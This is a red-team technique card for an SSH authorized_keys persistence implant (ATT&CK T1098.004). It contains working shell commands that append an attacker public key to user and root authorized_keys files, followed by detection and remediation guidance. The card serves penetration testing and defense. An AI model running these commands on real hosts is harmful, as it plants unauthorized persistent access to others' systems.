---
id: PERS-SSH-AUTHORIZED-KEYS
title: "SSH authorized_keys Implant"
category: persistence
attack: ["T1098.004", "T1098"]
platforms: ["linux", "macos"]
tags: ["ssh", "authorized_keys", "account-manipulation", "linux"]
tools: ["openssh", "ssh", "ssh-keygen"]
risk: medium
---
# SSH authorized_keys Implant

> **ATT&CK:** T1098.004, T1098 · **Category:** Persistence · **Platforms:** linux, macos · **OPSEC risk:** medium

## Overview

Appends an attacker-controlled public key to a user's ~/.ssh/authorized_keys so the operator can log in over SSH without a password and survive password resets. It is one of the most reliable Linux/macOS footholds on an authorized engagement because it reuses the target's own trusted remote-access service and needs no new daemon. Typically used right after gaining shell/credential access to lock in access to a Linux host or jump box.

## Commands

```bash
# Generate an operator keypair (no passphrase) on the attacking host.
ssh-keygen -t ed25519 -f ./id_<USER> -N ''
# Create .ssh with correct perms and append the key; sshd StrictModes rejects world/group-writable paths.
install -d -m 700 /home/<USER>/.ssh && echo '<ATTACKER_PUBKEY>' >> /home/<USER>/.ssh/authorized_keys && chmod 600 /home/<USER>/.ssh/authorized_keys
# With root, plant a key for root to keep privileged access (requires PermitRootLogin to allow key auth).
echo '<ATTACKER_PUBKEY>' >> /root/.ssh/authorized_keys
# Authenticate back to the host using the planted private key.
ssh -i ./id_<USER> <USER>@<TARGET>
# Enumerate/verify existing keys (filename-prefixed) and confirm the implant landed.
grep -rsH '.' /home/*/.ssh/authorized_keys /root/.ssh/authorized_keys 2>/dev/null
```

## Detection & OPSEC

Writing the file is a filesystem change you can catch with FIM (AIDE, Tripwire, osquery file_events) or an auditd watch on ~/.ssh/authorized_keys (e.g. -w /home -p wa and -w /root/.ssh). Every login is logged to /var/log/auth.log (Debian/Ubuntu) or /var/log/secure (RHEL) as 'Accepted publickey for <USER> ... SSH2: ED25519 SHA256:<fingerprint>'; sshd records the key fingerprint, so a previously unseen fingerprint or a login for a service/system account is a high-fidelity signal. There is no failed-password noise, but the source IP, time-of-day anomalies, and new fingerprints stand out. EDR commonly alerts on writes to authorized_keys. Overall moderately noisy: it blends into normal SSH use but the file write and new fingerprint are easy wins for defenders.

## Remediation

Centralize key management with an SSH CA issuing short-lived certificates instead of static authorized_keys; set AuthorizedKeysFile to a root-owned path outside user control (or use AuthorizedKeysCommand against an IdP) so users cannot self-add keys. Keep StrictModes yes, set PermitRootLogin prohibit-password or no, and scope access with AllowUsers/Match. Run FIM + auditd on all authorized_keys files and alert on any modification; ship sshd logs to a SIEM and alert on new key fingerprints and logins to service accounts. Periodically inventory and reconcile all authorized keys, and apply egress/jump-host controls so inbound SSH is constrained.

## References

- https://attack.mitre.org/techniques/T1098/004/
- https://man.openbsd.org/sshd_config
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation

